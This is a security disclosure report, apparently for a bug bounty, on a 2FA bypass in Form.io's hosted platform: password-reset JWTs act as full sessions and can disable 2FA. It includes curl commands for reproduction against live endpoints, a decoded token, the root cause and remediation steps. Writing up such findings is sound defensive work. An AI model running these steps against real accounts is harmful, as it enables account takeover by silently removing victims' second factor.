# 2FA bypass in Form.io hosted accounts: the password-reset session token is a full session and can disable 2FA

![Severity](https://img.shields.io/badge/Severity-Critical-red)
![CVSS](https://img.shields.io/badge/CVSS_3.1-9.1-critical)
![Class](https://img.shields.io/badge/Class-2FA_Bypass-orange)
![Auth](https://img.shields.io/badge/Requires-Email_/_Reset_Link-blue)

| | |
|---|---|
| **Program / asset** | Form.io hosted platform — `api.form.io`, `formio.form.io`, `portal.form.io` |
| **Class** | Broken authentication → 2FA bypass / session handling (CWE-287, CWE-304) |
| **Severity** | **Critical** |
| **CVSS 3.1** | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` = **9.1** |
| **Researchers** | [Pallavii5](https://github.com/Pallavii5), Palalvi |
| **Date** | 2026-12-15 |
| **Evidence** | [evidence/](evidence/) · [screenshots/](screenshots/) · [poc.sh](poc.sh) |

---

## 1. Summary

Form.io's hosted accounts support TOTP-based two-factor authentication. The password-reset flow, however, issues a JWT that **does not carry the `isSecondFactorAuthenticated` claim** and is accepted as a **fully authenticated session** even while 2FA is enabled.

That reset JWT can call `POST /2fa/turn-off` and disable 2FA **without supplying any TOTP or recovery code**. Anyone who can read the account email — or intercept the reset link — bypasses the second factor and can silently strip it from the account.

The same reset token is a full API session: `GET /current` returns the complete user document instead of `{"isTwoFactorAuthenticationRequired":true}`.

---

## 2. Affected asset

Hosted Form.io authentication on `api.form.io` / `formio.form.io` (the platform, not a tenant form configuration):

| Endpoint | Role in the issue |
|---|---|
| `POST /user/login/submission` | Issues a pending "2FA required" token when 2FA is on |
| `POST /sendpasswordreset/submission` | Emails a reset link containing the JWT |
| `GET /current` | Should require a completed 2FA session |
| `POST /2fa/turn-off` | Accepts the reset JWT and disables 2FA |

---

## 3. Steps to reproduce

1. On any hosted Form.io account, enable TOTP 2FA in **Account Settings → Two-Factor Authentication** (scan the QR, confirm a code). The account now has 2FA on.

2. Confirm that the password-only login is gated:

   ```bash
   curl -s -X POST https://formio.form.io/user/login/submission \
     -H 'Content-Type: application/json' \
     -d '{"data":{"email":"<account>","password":"<password>"}}'
   # 200 {"isTwoFactorAuthenticationRequired":true}
   ```

   The response's `x-jwt-token` is a pending token with
   `"isSecondFactorAuthenticated": false`.

3. Request a password reset (portal **Forgot your password?**, or the API with a solved captcha):

   ```bash
   curl -s -X POST https://formio.form.io/sendpasswordreset/submission \
     -H 'Content-Type: application/json' \
     -d '{"data":{"email":"<account>","captcha":<siteverify-object>}}'
   ```

4. Open the reset email. The link is:

   ```
   https://portal.form.io/?token=<JWT>#/resetpass
   ```

   Decode the JWT payload — it contains **no `isSecondFactorAuthenticated` claim**:

   ```json
   {
     "user": {"_id": "..."},
     "iss": "https://api.form.io",
     "sub": "...",
     "jti": "...",
     "iat": 1797363306,
     "exp": 1797370506
   }
   ```

5. Use that reset JWT as a session, **without any TOTP code**:

   ```bash
   curl -s https://api.form.io/current -H "x-jwt-token: <reset JWT>"
   # 200 { "_id": "...", "data": {...}, "roles": [...], ... }   ← full user, no 2FA prompt
   ```

6. Disable 2FA with the same reset JWT:

   ```bash
   curl -s -X POST https://formio.form.io/2fa/turn-off \
     -H "x-jwt-token: <reset JWT>" -H 'Content-Type: application/json' -d '{}'
   # 200 {"success":true}
   ```

7. Log in with the password only — 2FA is no longer required.

A runnable helper is in [`poc.sh`](poc.sh) (steps 1, 3 and 4 are interactive because of the captcha/email).

---

## 4. Expected vs. actual

**Expected:** while 2FA is enabled, a password-reset link should either (a) be a *pending* session that still requires the second factor to obtain a full session, or (b) at minimum not be able to change 2FA settings without the second factor.

**Actual:** the reset JWT is treated as a fully authenticated session, returns the full user document from `/current`, and can call `/2fa/turn-off` successfully with no TOTP or recovery code.

---

## 5. Root cause

- The 2FA gate is applied to tokens produced by the login form (which carry `isSecondFactorAuthenticated: false`), but the password-reset token is minted through a different code path that omits the claim and is therefore treated as fully authenticated.
- `/2fa/turn-off` accepts any fully authenticated token and does not require a step-up (TOTP/recovery code) before changing 2FA state.
- Related: enabling 2FA does **not** invalidate sessions issued before enrollment. A pre-2FA token (valid ~1 year) can also call `/2fa/turn-off` with no second factor.

---

## 6. Impact

- **2FA bypass:** an attacker with access to the account email (or the reset link from email logs/forwarding) obtains a full session even when 2FA is enabled.
- **Silent 2FA removal:** `POST /2fa/turn-off` succeeds with the reset token, so the second factor can be permanently removed and future logins need only the password.
- **Pre-enrollment sessions:** any old session token can also disable 2FA, so enabling 2FA does not protect accounts with existing sessions.
- **Availability (secondary):** 30 wrong passwords lock login for ~28–30 minutes (`401 You must wait 28 minutes before you can login.`); 5 wrong TOTP codes lock 2FA for ~10 minutes and downgrade existing 2FA sessions to `isTwoFactorAuthenticationRequired: true`.

---

## 7. Visual proof

### 7.1 2FA enabled — login step requires the second factor

![Login requires 2FA](screenshots/01-login-requires-2fa.png)

### 7.2 The reset JWT has no second-factor claim

![Reset claims](screenshots/02-reset-claims.png)

### 7.3 The reset token is a full session

![Reset full session](screenshots/03-reset-full-session.png)

### 7.4 The reset token disables 2FA — no code supplied

![Turn off 2FA](screenshots/04-turnoff.png)

---

## 8. Evidence files

| File | Contents |
|---|---|
| [`evidence/01-login-requires-2fa.txt`](evidence/01-login-requires-2fa.txt) | `{"isTwoFactorAuthenticationRequired":true}` |
| [`evidence/02-reset-token-claims.json`](evidence/02-reset-token-claims.json) | Reset JWT payload — no `isSecondFactorAuthenticated` |
| [`evidence/03-current-with-reset-token.json`](evidence/03-current-with-reset-token.json) | Full user returned by `/current` with the reset token |
| [`evidence/04-turnoff-with-reset-token.txt`](evidence/04-turnoff-with-reset-token.txt) | `{"success":true}` from `/2fa/turn-off` |
| [`evidence/05-login-lockout.txt`](evidence/05-login-lockout.txt) | Password-login lockout message |

---

## 9. Remediation

1. **Mark reset-issued JWTs as pending:** include `isSecondFactorAuthenticated: false` (or an equivalent claim) so a reset token cannot act as a full session until the second factor is completed.
2. **Require step-up for 2FA changes:** require the current TOTP or a recovery code for `POST /2fa/turn-off` (and for `turn-on`/secret rotation).
3. **Invalidate pre-enrollment sessions when 2FA is enabled**, or mark them for re-authentication.
4. **Fix lockout side effects:** a 2FA lockout should not downgrade already-authenticated 2FA sessions; return a clear retry-after.
5. **Verify:** with 2FA on, a reset token should return `{"isTwoFactorAuthenticationRequired":true}` from `/current`, and `/2fa/turn-off` should fail without a code.

---

## 10. References

- Form.io 2FA / authentication docs — https://help.form.io/
- CWE-287: Improper Authentication
- CWE-304: Missing Critical Step in Authentication
- OWASP: Two-Factor Authentication bypass patterns

---

## 11. Timeline

| Date | Event |
|---|---|
| 2026-12-13 | 2FA behavior first observed during platform testing |
| 2026-12-15 | Reset-token bypass confirmed; evidence and screenshots captured |
| 2026-12-15 | Report prepared |

*Researchers: Pallavii5, Palalvi · read-only and auth-flow testing on Form.io's hosted platform.*
